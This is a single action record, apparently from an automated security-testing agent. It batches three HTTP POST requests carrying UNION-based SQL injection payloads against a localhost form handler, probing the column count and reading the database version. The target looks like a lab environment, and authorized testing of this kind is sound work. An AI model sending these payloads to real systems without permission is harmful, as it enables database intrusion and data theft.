# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: ORDER BY已无差异，批量验证UNION SELECT后收口

## Params

```json
{"@action":"tool_compose","human_readable_thought":"ORDER BY已无差异，批量验证UNION SELECT后收口","identifier":"union_sqli_batch_verify","next_movements":[{"id":"union_verify","op":"doing"}],"tool_compose_payload":"[{\"call_id\":\"union_select_3\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /send.php with name=test' UNION SELECT 1,2,3-- - to check if any number echoes in response\",\"depends_on\":[],\"params\":{\"url\":\"http://127.0.0.1:32858/send.php\",\"method\":\"POST\",\"content-type\":\"application/x-www-form-urlencoded\",\"post-params\":\"name=test' UNION SELECT 1,2,3-- -\u0026email=test@a.com\u0026subject=1\u0026message=1\",\"redirect-times\":0,\"timeout\":10}},{\"call_id\":\"union_select_nulls\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /send.php with name=test' UNION SELECT NULL,NULL,NULL-- - to detect column count mismatch error\",\"depends_on\":[],\"params\":{\"url\":\"http://127.0.0.1:32858/send.php\",\"method\":\"POST\",\"content-type\":\"application/x-www-form-urlencoded\",\"post-params\":\"name=test' UNION SELECT NULL,NULL,NULL-- -\u0026email=test@a.com\u0026subject=1\u0026message=1\",\"redirect-times\":0,\"timeout\":10}},{\"call_id\":\"union_version\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST /send.php with name=' UNION SELECT 1,version(),3-- - to check if version string appears in response\",\"depends_on\":[],\"params\":{\"url\":\"http://127.0.0.1:32858/send.php\",\"method\":\"POST\",\"content-type\":\"application/x-www-form-urlencoded\",\"post-params\":\"name=' UNION SELECT 1,version(),3-- -\u0026email=test@a.com\u0026subject=1\u0026message=1\",\"redirect-times\":0,\"timeout\":10}}]"}
```

